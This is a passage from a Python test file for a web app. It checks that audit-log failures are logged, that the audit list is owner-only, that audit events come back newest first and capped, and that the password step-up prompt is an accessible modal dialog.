            with patch.object(main.database, "add_audit_event", AsyncMock(side_effect=RuntimeError("locked"))):
                await main._audit("delete_critical_volumes", "storj", "deleted")

        with caplog.at_level("ERROR"):
            asyncio.run(run())
        assert any(r.levelname == "ERROR" and "delete_critical_volumes" in r.getMessage() for r in caplog.records)

    def test_the_list_is_owner_only(self, db):
        with (
            patch.object(main, "_require_owner", side_effect=HTTPException(status_code=403)),
            pytest.raises(HTTPException),
        ):
            asyncio.run(main.api_audit(_request()))

    def test_newest_first_and_capped(self, db):
        async def run():
            for n in range(5):
                await database.add_audit_event("a", f"t{n}", "ok")
            return await database.get_audit_events(3)

        rows = asyncio.run(run())
        assert [r["target"] for r in rows] == ["t4", "t3", "t2"]


def test_the_step_up_prompt_is_a_named_modal_dialog():
    """A screen reader announces the prompt by its title, not just a bare password field."""
    html = english_source("app/templates/base.html")
    block = html[html.index('id="stepup-modal"') :]
    block = block[: block.index('id="stepup-password"')]
    dialog = re.search(r'<div class="modal[^"]*"([^>]*)>', block)
    assert dialog, block
    attrs = dict(re.findall(r'([\w-]+)="([^"]*)"', dialog.group(1)))
    assert attrs.get("role") == "dialog" and attrs.get("aria-modal") == "true"
    title = attrs.get("aria-labelledby")
    assert title and re.search(rf'<h3[^>]*id="{title}"[^>]*>Confirm with your password</h3>', block)
